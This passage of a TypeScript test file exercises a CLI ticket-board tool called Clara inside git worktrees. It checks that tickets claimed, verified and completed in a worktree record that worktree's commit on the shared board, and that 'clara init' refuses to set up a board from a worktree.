    await s.ok(['init', '--yes', '--key', 'WEB']);
    // Double quotes outside, single inside: the one form both sh and cmd.exe read the same.
    const script = "console.log(require('node:path').basename(process.cwd()))";
    await s.ok([
      'config',
      'checks',
      JSON.stringify([{ name: 'where', run: `"${process.execPath}" -e "${script}"` }]),
    ]);
    s.git('add', '.clara');
    s.git('commit', '-q', '-m', 'chore: set up Clara');
    await s.ok(['add', 'Sign-in links']);
    await s.ok(['trust', '--yes']);

    const tree = join(s.dir, '..', `${s.dir.split(/[\\/]/).at(-1)}-links`);
    s.git('worktree', 'add', '-q', '-b', 'feature/links', tree);
    try {
      writeFileSync(join(tree, 'links.js'), 'export {};\n');
      execFileSync('git', ['add', 'links.js'], { cwd: tree });
      execFileSync('git', ['commit', '-q', '-m', 'feat: links'], { cwd: tree });
      const head = execFileSync('git', ['rev-parse', 'HEAD'], {
        cwd: tree,
        encoding: 'utf8',
      }).trim();
      expect(head).not.toBe(s.git('rev-parse', 'HEAD').trim());

      // Work started in the worktree lands on the one board, and trust carries over.
      await s.ok(['claim', '1', ...AGENT], { cwd: tree });
      await s.ok(['add', 'Found while working: expire links'], { cwd: tree });
      expect(await s.ok(['list'])).toContain('Found while working');
      expect(existsSync(join(tree, '.clara', 'tickets', 'WEB-2.md'))).toBe(false);

      const verified = JSON.parse(await s.ok(['verify', '1', '--json', ...AGENT], { cwd: tree }));
      expect(verified.commit).toBe(head);
      expect(verified.results[0].tail).toBe(tree.split(/[\\/]/).at(-1));
      await s.ok(['complete', '1', 'Links', ...AGENT], { cwd: tree });
      const shown = JSON.parse(await s.ok(['log', '1', '--json']));
      const completed = shown.events.find((event: { kind: string }) => event.kind === 'completed');
      expect(completed.data.commit).toBe(head);
    } finally {
      s.git('worktree', 'remove', '--force', tree);
    }
  });

  it('will not set up a board from a worktree (CLA-33)', async () => {
    const s = cliSession({ git: true });
    const tree = join(s.dir, '..', `${s.dir.split(/[\\/]/).at(-1)}-tree`);
    s.git('worktree', 'add', '-q', '-b', 'feature/tree', tree);
    try {
      // The board would land in the main checkout, on the branch that checkout is on, while
      // the person reads that it was made here. So init says where to run it instead.
      const refused = await s.clara(['init', '--yes', '--key', 'WEB'], { cwd: tree });
      expect(refused.code).toBe(1);
      expect(refused.err).toContain('git worktree');
      expect(refused.err).toContain(s.dir.split(/[\\/]/).at(-1));
      expect(refused.err).toContain('Run `clara init` in the main checkout');
      expect(existsSync(join(s.dir, '.clara'))).toBe(false);
      expect(existsSync(join(tree, '.clara'))).toBe(false);

      // Bare clara on a terminal says the same, rather than offering a set-up that would fail.
      const home = await s.clara([], { cwd: tree, tty: true });
      expect(home.code).toBe(0);
      expect(home.out).toContain('git worktree');
      expect(s.asked).toEqual([]);

      const json = await s.clara(['init', '--yes', '--json'], { cwd: tree });
      expect(json.out).toBe('');
      expect(JSON.parse(json.err)).toMatchObject({ error: { code: 'NO_BOARD' } });

      // Set up in the main checkout, the worktree finds it.
      await s.ok(['init', '--yes', '--key', 'WEB']);
      expect(await s.ok(['add', 'Sign-in links'], { cwd: tree })).toContain('WEB-1');
      const again = await s.clara(['init', '--yes'], { cwd: tree });
      expect(again.code).toBe(1);
      expect(again.err).toContain('already');
    } finally {
      s.git('worktree', 'remove', '--force', tree);
    }
  });
});
